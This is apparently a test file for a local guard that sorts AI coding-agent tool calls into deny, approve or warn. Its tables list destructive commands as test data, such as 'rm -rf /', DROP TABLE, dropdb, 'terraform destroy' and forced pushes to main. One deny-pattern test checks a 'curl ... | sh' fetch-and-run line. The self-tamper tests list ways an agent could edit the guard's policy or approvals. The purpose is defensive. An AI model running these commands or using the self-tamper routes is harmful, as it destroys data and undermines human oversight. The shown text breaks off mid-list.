"""Table-driven tests for the destructive / deploy / payment / install detectors."""
from __future__ import annotations

import dataclasses
import os
from dataclasses import dataclass
from datetime import UTC
from pathlib import Path
from typing import Any

import pytest

from agentsentinel_local.call import ToolCall
from agentsentinel_local.detectors import BUILTIN_IDS, Finding, detect

DENY_BUILTIN = (
    "sql-drop",
    "sql-truncate",
    "rm-rf-outside-workdir",
    "force-push-main",
    "delete-volume",
    "delete-database",
)


@dataclass(frozen=True)
class Pol:
    """Stand-in for LocalPolicy: only the attributes detect() may read."""

    deny_builtin: tuple[str, ...] = DENY_BUILTIN
    deny_tools: tuple[str, ...] = ("*delete_database*", "*drop_database*", "*delete_volume*")
    deny_patterns: tuple[str, ...] = ()
    approve_builtin: tuple[str, ...] = ("deploy", "payment")
    approve_tools: tuple[str, ...] = ("*refund*", "*payout*", "*transfer*", "*payment*", "*charge*")
    warn_builtin: tuple[str, ...] = ("unofficial-install",)


@pytest.fixture()
def env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> dict[str, Any]:
    home = tmp_path / "home"
    home.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    work = tmp_path / "proj"
    (work / "build").mkdir(parents=True)
    (work / ".git").mkdir()
    (work / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
    os.symlink(outside, work / "escape")
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("USERPROFILE", str(home))
    return {"work": work, "home": home, "outside": outside}


def sh(command: str, cwd: str | None, **extra: Any) -> ToolCall:
    return ToolCall(harness="claude-code", tool="Bash", kind="shell", args={"command": command}, cwd=cwd, **extra)


def best_of(call: ToolCall, pol: Any, runs: int = 5) -> tuple[list[Finding], float]:
    """detect() result and the fastest of ``runs`` cold runs (min measures the algorithm, not scheduler noise)."""
    import time

    from agentsentinel_local import detectors

    best = float("inf")
    found: list[Finding] = []
    for _ in range(runs):
        detectors._parsed.cache_clear()  # every run pays the parse, as a fresh process would
        start = time.perf_counter()
        found = detect(call, pol)
        best = min(best, time.perf_counter() - start)
    return found, best


def effects(findings: list[Finding]) -> dict[str, str]:
    return {f.rule_id: f.effect for f in findings}


RM_DENY = {"rm-rf-outside-workdir": "deny"}
RM_APPROVE = {"rm-rf-unresolved": "approve"}

# (id, command, expected rule->effect) run with cwd = the git work dir (branch main).
SHELL_CASES = [
    # Review focus 1: hidden destructive verbs, all denied.
    ("sudo_rm_rf_home", "sudo rm -rf ~", RM_DENY),
    ("cd_root_rm_star", "cd / && rm -rf *", {**RM_DENY, **RM_APPROVE}),
    ("bash_c_drop_table", "bash -c \"psql -c 'DROP TABLE x'\"", {"sql-drop": "deny"}),
    ("xargs_rm_rf", "xargs rm -rf", RM_DENY),
    ("find_xargs_rm_rf", "find / -name x | xargs rm -rf", RM_DENY),
    ("push_plus_main", "git push origin +main", {"force-push-main": "deny"}),
    ("push_force_implicit_main", "git push -f", {"force-push-main": "deny"}),
    # Review focus 2: unresolvable targets are approve, never allow.
    ("rm_variable", "rm -rf $DIR", RM_APPROVE),
    ("rm_variable_braced", 'rm -rf "${DIR}/x"', RM_APPROVE),
    ("rm_cwd_var_parent", 'rm -rf "$CWD/../x"', RM_APPROVE),
    ("rm_backtick", "rm -rf `pwd`/x", RM_APPROVE),
    ("rm_root_glob", "rm -rf /*", {**RM_DENY, **RM_APPROVE}),
    ("rm_home_glob", "rm -rf ~/*", {**RM_DENY, **RM_APPROVE}),
    ("rm_unknown_user", "rm -rf ~no_such_user_zz/x", RM_APPROVE),
    ("rm_brace_expansion", "rm -rf {build,/x}", RM_APPROVE),
    ("rm_dot_star_matches_parent", "rm -rf .*", RM_APPROVE),
    ("rm_line_continuation", "rm -rf \\\n/", RM_DENY),
    # Global flags before the subcommand (review fix 4).
    ("terraform_chdir_destroy", "terraform -chdir=infra destroy", {"delete-database": "deny"}),
    ("terraform_apply_destroy", "terraform apply -destroy -auto-approve", {"delete-database": "deny", "deploy": "approve"}),
    ("abs_dropdb", "/usr/bin/dropdb prod", {"delete-database": "deny"}),
    ("abs_terraform_chdir", "/usr/local/bin/terraform -chdir=x destroy", {"delete-database": "deny"}),
    ("abs_docker_volume_rm", "/usr/bin/docker volume rm x", {"delete-volume": "deny"}),
    ("abs_kubectl_apply", "/usr/local/bin/kubectl apply -f x", {"deploy": "approve"}),
    ("abs_sudo_kubectl_n_apply", "sudo /usr/local/bin/kubectl -n p apply -f x", {"deploy": "approve"}),
    ("aws_profile_rds", "aws --profile prod rds delete-db-instance --db-instance-identifier x", {"delete-database": "deny"}),
    ("aws_region_volume", "aws --region us-east-1 ec2 delete-volume --volume-id v", {"delete-volume": "deny"}),
    ("gcloud_project_sql", "gcloud --project p sql instances delete x", {"delete-database": "deny"}),
    ("docker_context_volume_rm", "docker --context prod volume rm x", {"delete-volume": "deny"}),
    ("kubectl_n_apply", "kubectl -n prod apply -f x.yaml", {"deploy": "approve"}),
    ("kubectl_n_delete_pvc", "kubectl --namespace prod delete pvc x", {"delete-volume": "deny"}),
    ("helm_n_upgrade", "helm -n x upgrade a b", {"deploy": "approve"}),
    ("npm_workspace_publish", "npm --workspace a publish", {"deploy": "approve"}),
    ("vercel_prod_still", "vercel --prod", {"deploy": "approve"}),
    # docker compose down -v (R9).
    ("compose_down_v", "docker compose down -v", {"delete-volume": "deny"}),
    ("compose_down_volumes", "docker compose down --volumes", {"delete-volume": "deny"}),
    ("compose_down_combined", "docker compose down -rv", {"delete-volume": "deny"}),
    ("compose_f_down_v", "docker compose -f x.yml down -v", {"delete-volume": "deny"}),
    ("docker_context_compose_down_v", "docker --context prod compose down -v", {"delete-volume": "deny"}),
    ("dash_compose_down_v", "docker-compose down -v", {"delete-volume": "deny"}),
    ("compose_down_plain", "docker compose down", {}),
    ("compose_down_orphans", "docker compose down --remove-orphans", {}),
    ("compose_up_v", "docker compose up -d -v", {}),
    # git push of every branch (review fix 5).
    ("push_all_force_feature", "git push --all --force", {"force-push-main": "deny"}),
    ("push_all_f_origin", "git push origin --all -f", {"force-push-main": "deny"}),
    ("push_mirror_alone", "git push --mirror", {"force-push-main": "deny"}),
    ("push_all_plain", "git push --all", {"deploy": "approve"}),  # R62: includes the current branch, main
    ("rm_symlink_out", "rm -rf escape", RM_DENY),
    ("rm_symlink_out_nested", "rm -rf escape/sub", RM_DENY),
    # rm outside / inside working folder.
    ("rm_inside", "rm -rf ./build", {}),
    ("rm_inside_glob", "rm -rf build/*", {}),
    ("rm_cwd_glob", "rm -rf *", {}),
    ("rm_cwd_itself", "rm -rf .", RM_DENY),
    ("rm_parent", "rm -rf ..", RM_DENY),
    ("rm_parent_sibling", "rm -rf ../other", RM_DENY),
    ("rm_absolute_root", "rm -rf /", RM_DENY),
    ("rm_fr", "rm -fr /x", RM_DENY),
    ("rm_capital_r", "rm -Rf /x", RM_DENY),
    ("rm_long_flags", "rm --recursive --force /x", RM_DENY),
    ("rm_split_flags", "rm -r -f /x", RM_DENY),
    ("rm_double_dash", "rm -rf -- /x", RM_DENY),
    ("rm_recursive_only", "rm -r /x", RM_DENY),
    ("rm_not_recursive", "rm -f /x", {}),
    ("rm_nested_bash", "bash -c 'rm -rf /x'", RM_DENY),
    ("rm_eval", "eval rm -rf /x", RM_DENY),
    ("rm_substitution", "echo $(rm -rf /x)", RM_DENY),
    ("rm_after_cd_outside", "cd /tmp && rm -rf build", RM_DENY),
    ("rm_after_cd_inside", "cd build && rm -rf ../build", {}),
    ("rm_after_cd_variable", "cd $X && rm -rf build", RM_APPROVE),
    ("find_delete_outside", "find /var -name x -delete", RM_DENY),
    ("find_delete_inside", "find . -name '*.pyc' -delete", {}),
    ("find_exec_rm_outside", "find / -exec rm -rf {} +", RM_DENY),
    ("find_no_delete", "find / -name x", {}),
    # Benign and accepted false positive.
    ("ls_la", "ls -la", {}),
    ("echo_drop_phrase", 'echo "drop table is a phrase"', {"sql-drop": "deny"}),
    ("echo_hello", "echo hello && git status", {}),
    # SQL via CLI.
    ("psql_truncate", "psql -c 'truncate users'", {"sql-truncate": "deny"}),
    ("mysql_drop_schema", 'mysql -e "drop   schema prod"', {"sql-drop": "deny"}),
    ("sqlite_comment_split", "sqlite3 db 'DROP/**/TABLE t'", {"sql-drop": "deny"}),
    ("select_is_fine", "psql -c 'select 1'", {}),
    # git push.
    ("push_force_feature", "git push --force origin feature", {}),
    ("push_force_main", "git push --force origin main", {"force-push-main": "deny"}),
    ("push_force_master", "git push -f origin master", {"force-push-main": "deny"}),
    ("push_lease_main", "git push --force-with-lease origin main", {"force-push-main": "deny"}),
    ("push_lease_ref_main", "git push --force-with-lease=main:abc origin main", {"force-push-main": "deny"}),
    ("push_refspec_dst_main", "git push -f origin HEAD:refs/heads/main", {"force-push-main": "deny"}),
    ("push_delete_main", "git push origin :main", {"force-push-main": "deny"}),
    ("push_head_force_on_main", "git push -f origin HEAD", {"force-push-main": "deny"}),
    ("push_plus_feature", "git push origin +feature", {}),
    ("push_mirror_force", "git push --mirror -f", {"force-push-main": "deny"}),
    ("push_git_c_flag", "git -C . push -f origin main", {"force-push-main": "deny"}),
    ("push_plain_main", "git push origin main", {"deploy": "approve"}),
    ("push_plain_feature", "git push origin feature", {}),
    ("push_plain_implicit", "git push", {"deploy": "approve"}),  # R62: on main
    ("push_plain_remote", "git push origin", {"deploy": "approve"}),  # R62: on main
    ("push_plain_upstream", "git push -u origin", {"deploy": "approve"}),
    ("push_tags_only", "git push --tags", {}),  # tags only, no branch
    ("git_status", "git status", {}),
    # delete-volume / delete-database.
    ("docker_volume_rm", "docker volume rm data", {"delete-volume": "deny"}),
    ("docker_volume_prune", "docker volume prune -f", {"delete-volume": "deny"}),
    ("docker_system_prune_volumes", "docker system prune -a --volumes", {"delete-volume": "deny"}),
    ("docker_system_prune_plain", "docker system prune", {}),
    ("kubectl_delete_pvc", "kubectl delete pvc data", {"delete-volume": "deny"}),
    ("kubectl_delete_ns", "kubectl -n x delete namespace prod", {"delete-volume": "deny"}),
    ("kubectl_delete_pod", "kubectl delete pod foo", {}),
    ("railway_volume_delete", "railway volume delete", {"delete-volume": "deny"}),
    ("fly_volumes_destroy", "fly volumes destroy vol_1", {"delete-volume": "deny"}),
    ("aws_delete_volume", "aws ec2 delete-volume --volume-id v", {"delete-volume": "deny"}),
    ("gcloud_disks_delete", "gcloud compute disks delete d1", {"delete-volume": "deny"}),
    ("dropdb", "dropdb prod", {"delete-database": "deny"}),
    ("aws_rds_instance", "aws rds delete-db-instance --db-instance-identifier x", {"delete-database": "deny"}),
    ("aws_rds_cluster", "aws rds delete-db-cluster --db-cluster-identifier x", {"delete-database": "deny"}),
    ("gcloud_sql_delete", "gcloud sql instances delete x", {"delete-database": "deny"}),
    ("supabase_reset", "supabase db reset", {"delete-database": "deny"}),
    ("terraform_destroy", "terraform destroy -auto-approve", {"delete-database": "deny"}),
    ("heroku_pg_reset", "heroku pg:reset DATABASE", {"delete-database": "deny"}),
    ("sudo_dropdb", "sudo -u postgres dropdb prod", {"delete-database": "deny"}),
    ("abs_path_binary", "/usr/local/bin/terraform destroy", {"delete-database": "deny"}),
    # deploy (approve).
    ("vercel_prod", "vercel --prod", {"deploy": "approve"}),
    ("vercel_deploy_prod", "vercel deploy --prod", {"deploy": "approve"}),
    ("vercel_preview", "vercel deploy", {}),
    ("railway_up", "railway up", {"deploy": "approve"}),
    ("fly_deploy", "fly deploy", {"deploy": "approve"}),
    ("kubectl_apply", "kubectl apply -f x.yaml", {"deploy": "approve"}),
    ("kubectl_rollout", "kubectl rollout restart deploy/x", {"deploy": "approve"}),
    ("terraform_apply", "terraform apply", {"deploy": "approve"}),
    ("helm_upgrade", "helm upgrade x ./chart", {"deploy": "approve"}),
    ("helm_install", "helm install x ./chart", {"deploy": "approve"}),
    ("npm_publish", "npm publish", {"deploy": "approve"}),
    ("twine_upload", "twine upload dist/*", {"deploy": "approve"}),
    ("cargo_publish", "cargo publish", {"deploy": "approve"}),
    ("gh_release_create", "gh release create v1", {"deploy": "approve"}),
    ("npm_install_is_fine", "npm install left-pad", {}),
    # unofficial-install (warn).
    ("claude_plugin_marketplace_add_url", "claude plugin marketplace add https://x.example/m.git", {"unofficial-install": "warn"}),
    ("claude_plugin_marketplace_add_git", "claude plugin marketplace add git+https://x/y", {"unofficial-install": "warn"}),
    ("claude_plugin_install_local", "claude plugin install ./my-plugin", {"unofficial-install": "warn"}),
    ("claude_plugin_install_official", "claude plugin install formatter@official", {}),
    ("codex_plugin_url", "codex plugin install https://x.example/p", {"unofficial-install": "warn"}),
    ("hermes_install", "hermes plugins install ~/p", {"unofficial-install": "warn"}),
    ("openclaw_install", "openclaw plugins install /opt/p", {"unofficial-install": "warn"}),
    ("npx_skills_add", "npx skills add https://github.com/a/b", {"unofficial-install": "warn"}),
    ("npx_y_skills_add", "npx -y skills add ../skills", {"unofficial-install": "warn"}),
    ("cursor_extension", "cursor --install-extension ./x.vsix", {"unofficial-install": "warn"}),
    ("pip_git", "pip install git+https://github.com/a/b", {"unofficial-install": "warn"}),
    ("python_m_pip_git", "python3 -m pip install git+https://github.com/a/b", {"unofficial-install": "warn"}),
    ("pip_plain", "pip install requests", {}),
]


@pytest.mark.parametrize("command,expected", [c[1:] for c in SHELL_CASES], ids=[c[0] for c in SHELL_CASES])
def test_shell_commands(env: dict[str, Any], command: str, expected: dict[str, str]) -> None:
    assert effects(detect(sh(command, str(env["work"])), Pol())) == expected


def test_review_focus_1_all_denied(env: dict[str, Any]) -> None:
    for command in (
        "sudo rm -rf ~",
        "cd / && rm -rf *",
        "bash -c \"psql -c 'DROP TABLE x'\"",
        "xargs rm -rf",
        "git push origin +main",
        "git push -f",
    ):
        assert "deny" in effects(detect(sh(command, str(env["work"])), Pol())).values(), command


def test_review_focus_2_unresolved_never_allows(env: dict[str, Any]) -> None:
    for command in ("rm -rf $DIR", "rm -rf /*", "rm -rf ~nobody_zz", "rm -rf escape"):
        found = effects(detect(sh(command, str(env["work"])), Pol()))
        assert found, command
        assert set(found.values()) <= {"approve", "deny"}


def test_rm_home_expands_to_home(env: dict[str, Any]) -> None:
    assert effects(detect(sh("rm -rf ~/proj", str(env["work"])), Pol())) == RM_DENY


def test_rm_inside_cwd_when_cwd_is_home(env: dict[str, Any]) -> None:
    assert effects(detect(sh("rm -rf ~/build", str(env["home"])), Pol())) == {}
    assert effects(detect(sh("rm -rf ~", str(env["home"])), Pol())) == RM_DENY


def test_rm_without_cwd_is_unresolved(env: dict[str, Any]) -> None:
    assert effects(detect(sh("rm -rf build", None), Pol())) == RM_APPROVE
    assert effects(detect(sh("rm -rf /x", None), Pol())) == RM_APPROVE


def test_rm_unresolved_follows_rm_rf_outside_workdir_toggle(env: dict[str, Any]) -> None:
    pol = Pol(deny_builtin=tuple(r for r in DENY_BUILTIN if r != "rm-rf-outside-workdir"))
    assert effects(detect(sh("rm -rf $DIR /x", str(env["work"])), pol)) == {}


# ---- force-push-main branch lookup ------------------------------------------------------------


def _git_head(path: Path, content: str) -> None:
    (path / ".git").mkdir(parents=True, exist_ok=True)
    (path / ".git" / "HEAD").write_text(content)


@pytest.mark.parametrize(
    "head,expected",
    [
        ("ref: refs/heads/main\n", {"force-push-main": "deny"}),
        ("ref: refs/heads/master\n", {"force-push-main": "deny"}),
        ("ref: refs/heads/feature/x\n", {}),
        ("0123456789abcdef0123456789abcdef01234567\n", {"force-push-main": "approve"}),
        ("", {"force-push-main": "approve"}),
    ],
    ids=["main", "master", "feature", "detached", "empty"],
)
def test_force_push_implicit_branch(tmp_path: Path, head: str, expected: dict[str, str]) -> None:
    _git_head(tmp_path, head)
    sub = tmp_path / "a" / "b"
    sub.mkdir(parents=True)  # git is found by walking up from a subdirectory
    assert effects(detect(sh("git push --force", str(sub)), Pol())) == expected


def test_force_push_no_git_or_no_cwd_is_approve(tmp_path: Path) -> None:
    bare = tmp_path / "nogit"
    bare.mkdir()
    assert effects(detect(sh("git push -f", str(bare)), Pol())) == {"force-push-main": "approve"}
    assert effects(detect(sh("git push -f", None), Pol())) == {"force-push-main": "approve"}


def test_force_push_worktree_gitfile(tmp_path: Path) -> None:
    gitdir = tmp_path / "main-repo" / ".git" / "worktrees" / "wt"
    gitdir.mkdir(parents=True)
    (gitdir / "HEAD").write_text("ref: refs/heads/main\n")
    wt = tmp_path / "wt"
    wt.mkdir()
    (wt / ".git").write_text(f"gitdir: {gitdir}\n")
    assert effects(detect(sh("git push -f", str(wt)), Pol())) == {"force-push-main": "deny"}
    (gitdir / "HEAD").write_text("ref: refs/heads/dev\n")
    assert effects(detect(sh("git push -f", str(wt)), Pol())) == {}


def test_force_push_worktree_relative_gitfile(tmp_path: Path) -> None:
    (tmp_path / "gd").mkdir()
    (tmp_path / "gd" / "HEAD").write_text("ref: refs/heads/master\n")
    wt = tmp_path / "wt"
    wt.mkdir()
    (wt / ".git").write_text("gitdir: ../gd\n")
    assert effects(detect(sh("git push -f", str(wt)), Pol())) == {"force-push-main": "deny"}


# ---- SQL in any tool / any string ---------------------------------------------------------------


def test_sql_in_mcp_query_arg() -> None:
    call = ToolCall("cursor", "mcp__db__execute", "mcp", {"query": "DROP TABLE users"})
    assert effects(detect(call, Pol())) == {"sql-drop": "deny"}


def test_sql_nested_in_args() -> None:
    call = ToolCall("cursor", "run_sql", "mcp", {"batch": [{"sql": "select 1"}, {"sql": "truncate t"}]})
    assert effects(detect(call, Pol())) == {"sql-truncate": "deny"}


@pytest.mark.parametrize(
    "kind,expected",
    [
        ("file_write", {}),  # writing a migration is not executing it
        ("mcp", {"sql-drop": "deny"}),
        ("web", {"sql-drop": "deny"}),
        ("other", {"sql-drop": "deny"}),
        ("file_read", {"sql-drop": "deny"}),
    ],
)
def test_sql_scan_by_kind(kind: str, expected: dict) -> None:
    call = ToolCall("codex", "write", kind, {"path": "m.sql", "content": "DROP DATABASE x;"})
    assert effects(detect(call, Pol())) == expected


def test_sql_in_shell_kind() -> None:
    call = ToolCall("codex", "Bash", "shell", {"command": "cat <<EOF > m.sql\nDROP DATABASE x;\nEOF"})
    assert effects(detect(call, Pol())) == {"sql-drop": "deny"}


def test_adversarial_comment_input_is_fast() -> None:
    for payload in ("DROP /*" * 30_000, "DROP " * 40_000, "/*" * 100_000 + "DROP"):
        call = ToolCall("cursor", "mcp__db__q", "mcp", {"q": payload})
        _, best = best_of(call, Pol())
        assert best < 0.05


def test_sql_scans_first_64kb_of_long_string() -> None:
    call = ToolCall("cursor", "q", "mcp", {"q": "drop table x; " + "a" * 200_000})
    assert effects(detect(call, Pol())) == {"sql-drop": "deny", "input-too-large": "approve"}


@pytest.mark.parametrize("kind", ["mcp", "web", "other", "file_read", "shell"])
def test_sql_hidden_past_64kb_is_approve_not_allow(kind: str) -> None:
    call = ToolCall("cursor", "q", kind, {"q": "a" * 70_000 + "DROP TABLE x"})
    assert effects(detect(call, Pol())) == {"input-too-large": "approve"}


def test_file_write_long_content_is_not_flagged() -> None:
    call = ToolCall("cursor", "Write", "file_write", {"content": "a" * 70_000 + "DROP TABLE x"})
    assert effects(detect(call, Pol())) == {}


@pytest.mark.parametrize(
    "command",
    ["echo '" + "x" * 200_000 + "'", "$(a)" * 50_000, "ls;" * 50_000, "echo " + "a " * 100_000],
    ids=["quoted", "substitutions", "segments", "words"],
)
def test_oversized_shell_input_is_bounded_and_approved(command: str) -> None:
    found, best = best_of(sh(command, "/proj"), Pol())
    assert best < 0.05
    assert effects(found) == {"input-too-large": "approve"}


def test_oversized_shell_input_keeps_detections_in_prefix() -> None:
    found = effects(detect(sh("dropdb prod; echo " + "a" * 200_000, "/proj"), Pol()))
    assert found == {"delete-database": "deny", "input-too-large": "approve"}


def test_input_too_large_is_always_on() -> None:
    pol = Pol(deny_builtin=(), approve_builtin=(), warn_builtin=())
    assert effects(detect(sh("a" * 100_000, "/proj"), pol)) == {"input-too-large": "approve"}


def test_sql_toggle_off() -> None:
    pol = Pol(deny_builtin=("sql-truncate",))
    call = ToolCall("cursor", "mcp__db__q", "mcp", {"query": "drop table x; truncate y"})
    assert effects(detect(call, pol)) == {"sql-truncate": "deny"}


def test_non_shell_kind_does_not_parse_shell() -> None:
    call = ToolCall("codex", "write", "file_write", {"command": "rm -rf /x"}, cwd="/proj")
    assert effects(detect(call, Pol())) == {}


# ---- which arg keys are shell commands -----------------------------------------------------------


@pytest.mark.parametrize("key", ["command", "cmd", "script", "input"])
def test_shell_arg_keys(key: str) -> None:
    call = ToolCall("grok", "shell", "shell", {key: "terraform destroy"}, cwd="/proj")
    assert effects(detect(call, Pol())) == {"delete-database": "deny"}


def test_shell_commands_list_joined_by_newline() -> None:
    call = ToolCall("grok", "shell", "shell", {"commands": ["ls", "dropdb prod"]}, cwd="/proj")
    assert effects(detect(call, Pol())) == {"delete-database": "deny"}


def test_unrelated_shell_arg_key_ignored() -> None:
    call = ToolCall("grok", "shell", "shell", {"description": "terraform destroy"}, cwd="/proj")
    assert effects(detect(call, Pol())) == {}


# ---- tool-name globs ---------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "tool,expected",
    [
        ("mcp__supabase__delete_database", {"delete-database": "deny"}),
        ("MCP__X__Drop_Database", {"delete-database": "deny"}),
        ("mcp__railway__delete_volume", {"delete-volume": "deny"}),
        ("mcp__stripe__create_refund", {"payment": "approve"}),
        ("Stripe_CHARGE_card", {"payment": "approve"}),
        ("mcp__bank__transfer_funds", {"payment": "approve"}),
        ("mcp__pay__payout", {"payment": "approve"}),
        ("mcp__shop__payment_intent", {"payment": "approve"}),
        ("mcp__stripe__list_customers", {}),
        ("Read", {}),
    ],
)
def test_tool_name_globs(tool: str, expected: dict[str, str]) -> None:
    assert effects(detect(ToolCall("cursor", tool, "mcp", {}), Pol())) == expected


def test_tool_globs_follow_policy_lists() -> None:
    pol = Pol(approve_tools=("*invoice*",), deny_tools=())
    assert effects(detect(ToolCall("x", "mcp__a__send_invoice", "mcp", {}), pol)) == {"payment": "approve"}
    assert effects(detect(ToolCall("x", "mcp__a__create_refund", "mcp", {}), pol)) == {}
    assert effects(detect(ToolCall("x", "mcp__a__delete_database", "mcp", {}), pol)) == {}


def test_payment_off_does_not_disable_the_explicit_approve_tools_list() -> None:
    # To stop holding payments, remove the globs from approve.tools; the built-in does not gate them.
    pol = Pol(approve_builtin=("deploy",))
    assert effects(detect(ToolCall("x", "mcp__a__refund", "mcp", {}), pol)) == {"payment": "approve"}
    assert effects(detect(ToolCall("x", "mcp__a__refund", "mcp", {}), Pol(approve_tools=()))) == {}


def test_custom_deny_tool_glob() -> None:
    pol = Pol(deny_tools=("*wipe_everything*",))
    assert effects(detect(ToolCall("x", "wipe_everything_now", "mcp", {}), pol)) == {"deny-tool": "deny"}


# ---- deny.patterns -------------------------------------------------------------------------------------


def test_deny_patterns_match_segments() -> None:
    pol = Pol(deny_patterns=(r"^curl .*\| ?sh$", r"kubectl\s+exec"))
    assert effects(detect(sh("echo hi; kubectl exec -it pod -- sh", "/proj"), pol)) == {"deny-pattern": "deny"}
    assert effects(detect(sh("kubectl get pods", "/proj"), pol)) == {}


def test_deny_pattern_sees_stripped_prefixes() -> None:
    pol = Pol(deny_patterns=(r"^kubectl exec",))
    assert effects(detect(sh("sudo kubectl exec x", "/proj"), pol)) == {"deny-pattern": "deny"}


def test_deny_patterns_empty_by_default() -> None:
    assert effects(detect(sh("curl x | sh", "/proj"), Pol())) == {}


# ---- dedupe, severity, toggles, detail hygiene -----------------------------------------------------------


def test_findings_deduped_per_rule(env: dict[str, Any]) -> None:
    found = detect(sh("rm -rf /a /b; rm -rf /c; psql -c 'drop table a; drop table b'", str(env["work"])), Pol())
    ids = [f.rule_id for f in found]
    assert len(ids) == len(set(ids))
    assert effects(found) == {**RM_DENY, "sql-drop": "deny"}


def test_strongest_effect_wins_per_rule(env: dict[str, Any]) -> None:
    # `git push -f` (branch unknown -> approve) after `git push -f origin main` (deny).
    _git_head(env["outside"], "0123456789abcdef0123456789abcdef01234567\n")
    found = detect(sh("git push -f; git push -f origin main", str(env["outside"])), Pol())
    assert effects(found) == {"force-push-main": "deny"}


def test_builtin_ids_are_the_configurable_ids() -> None:
    assert BUILTIN_IDS == frozenset(
        {
            "sql-drop",
            "sql-truncate",
            "rm-rf-outside-workdir",
            "force-push-main",
            "delete-volume",
            "delete-database",
            "deploy",
            "payment",
            "unofficial-install",
            "self-tamper",
            "secret-read",
        }
    )


def test_empty_policy_disables_everything(env: dict[str, Any]) -> None:
    pol = Pol(deny_builtin=(), deny_tools=(), approve_builtin=(), approve_tools=(), warn_builtin=())
    cmd = "rm -rf /; terraform destroy; git push -f origin main; vercel --prod; pip install git+https://x/y"
    assert detect(sh(cmd, str(env["work"])), pol) == []


def test_detail_never_has_long_values(env: dict[str, Any]) -> None:
    long = "x" * 300
    secret = "sk_live_" + "a" * 40
    found = detect(sh(f"rm -rf /{long} && psql -c 'drop table {secret}' && rm -rf {secret}", str(env["work"])), Pol())
    assert found
    for f in found:
        assert len(f.detail) <= 200
        assert long not in f.detail
        assert secret not in f.detail


def test_finding_is_frozen() -> None:
    f = Finding("sql-drop", "deny", "x")
    with pytest.raises(dataclasses.FrozenInstanceError):
        f.effect = "allow"  # type: ignore[misc]


def test_toolcall_is_frozen_with_defaults() -> None:
    call = ToolCall("claude-code", "Bash", "shell", {"command": "ls"})
    assert call.session_id is None and call.cwd is None and call.attended is None
    with pytest.raises(dataclasses.FrozenInstanceError):
        call.tool = "x"  # type: ignore[misc]


def test_unparsed_quote_still_detects(env: dict[str, Any]) -> None:
    assert effects(detect(sh("rm -rf /x 'unterminated", str(env["work"])), Pol())) == RM_DENY


# ---- self-tamper ---------------------------------------------------------

TAMPER_SHELL = [
    "agentsentinel-runtime allow-once abc123",
    "/usr/local/bin/agentsentinel-runtime login",
    "agentsentinel-runtime --verbose init --preset x",
    "echo hi && agentsentinel-runtime allow-once abc123",
    "bash -c 'agentsentinel-runtime allow-once abc123'",
    "python3 -m agent_sentinel.cli login",
    "python -m agentsentinel_local init",
    "python3 /opt/agentsentinel/run.py allow-once abc123",
    "echo x > ~/.config/agentsentinel/policy.yaml",
    "sed -i s/a/b/ /home/u/.local/state/agentsentinel/allow_once.json",
    "rm allow_once.json",
    "cp x agentsentinel/local.json",
    "del %APPDATA%\\agentsentinel\\policy.yaml",
    "cat ~/.config/agentsentinel/policy.yaml",
]


@pytest.mark.parametrize("command", TAMPER_SHELL)
def test_self_tamper_shell(env: dict[str, Any], command: str) -> None:
    assert effects(detect(sh(command, str(env["work"])), Pol())) == {"self-tamper": "deny"}


def test_self_tamper_literal_dirs(env: dict[str, Any], monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    cfg, state = tmp_path / "customcfg", tmp_path / "customstate"
    monkeypatch.setenv("AGENTSENTINEL_CONFIG_DIR", str(cfg))
    monkeypatch.setenv("AGENTSENTINEL_STATE_DIR", str(state))
    assert effects(detect(sh(f"touch {cfg}/x", None), Pol())) == {"self-tamper": "deny"}
    assert effects(detect(sh(f"touch {state}/x", None), Pol())) == {"self-tamper": "deny"}


@pytest.mark.parametrize(
    "args",
    [
        {"file_path": "/home/u/.config/agentsentinel/policy.yaml", "content": "x"},
        {"path": "/home/u/.local/state/agentsentinel/allow_once.json"},
        {"command": "*** Begin Patch\n*** Update File: /home/u/.config/agentsentinel/local.json\n"},
    ],
)
def test_self_tamper_file_write(env: dict[str, Any], args: dict[str, Any]) -> None:
    call = ToolCall(harness="claude-code", tool="Write", kind="file_write", args=args)
    assert effects(detect(call, Pol())) == {"self-tamper": "deny"}


def test_self_tamper_non_triggers(env: dict[str, Any]) -> None:
    read = ToolCall(
        harness="claude-code", tool="Read", kind="file_read", args={"file_path": "/home/u/.config/agentsentinel/policy.yaml"}
    )
    assert detect(read, Pol()) == []
    assert detect(sh("grep foo README.md", str(env["work"])), Pol()) == []
    assert detect(sh("agentsentinel-runtime check --harness codex", str(env["work"])), Pol()) == []
    ok = ToolCall(
        harness="claude-code", tool="Write", kind="file_write",
        args={"file_path": "/work/a.py", "content": "path = '.config/agentsentinel'"},
    )
    assert detect(ok, Pol()) == []


def test_self_tamper_is_hard_deny_in_engine(env: dict[str, Any]) -> None:
    from datetime import datetime

    from agentsentinel_local import presets
    from agentsentinel_local.engine import decide
    from agentsentinel_local.policy import parse_policy

    policy = parse_policy(presets.render("coding-agent"))
    for attended, signed in ((None, False), (False, True), (True, True)):
        call = sh("agentsentinel-runtime allow-once abc123", None, attended=attended)
        d = decide(call, policy, spent_today=0.0, now=datetime(2026, 12, 10, tzinfo=UTC), signed_in=signed)
        assert d.decision == "deny" and d.rule_id == "self-tamper"
        assert d.message == (
            "Blocked: Bash would change AgentSentinel's own settings or approvals (self-tamper)."
            " Make this change yourself in a terminal. To read it, use your file-reading tool."
        )


def test_self_tamper_linear_on_large_input(env: dict[str, Any]) -> None:
    big = "agentsentinel " + "a " * 40000
    _, best = best_of(sh(big, None), Pol())
    assert best < 0.05


@pytest.mark.parametrize(
    "command",
    [
        '"agentsentinel-runtime" allow-once abc123',
        "'agentsentinel-runtime' login",
        'sudo "agentsentinel-runtime.exe" init',
        'echo x > ~/.config/"agentsentinel"/policy.yaml',
        "cat ~/.local/'state'/agentsentinel/allow_once.json",
        'bash -c "\'agentsentinel\' allow-once abc123"',
    ],
)
def test_self_tamper_quoting(env: dict[str, Any], command: str) -> None:
    assert effects(detect(sh(command, None), Pol())) == {"self-tamper": "deny"}


_LAUNCHER = "/home/u/.claude/plugins/cache/agentsentinel/agentsentinel/0.1.0/libexec/agentsentinel"
_LAUNCHER_FORMS = [
    _LAUNCHER,  # absolute
    f"'{_LAUNCHER}'",  # quoted as the hints print it
    "'/home/u/it'\\''s/libexec/agentsentinel'",  # quoted with an embedded quote
    f'"{_LAUNCHER}"',
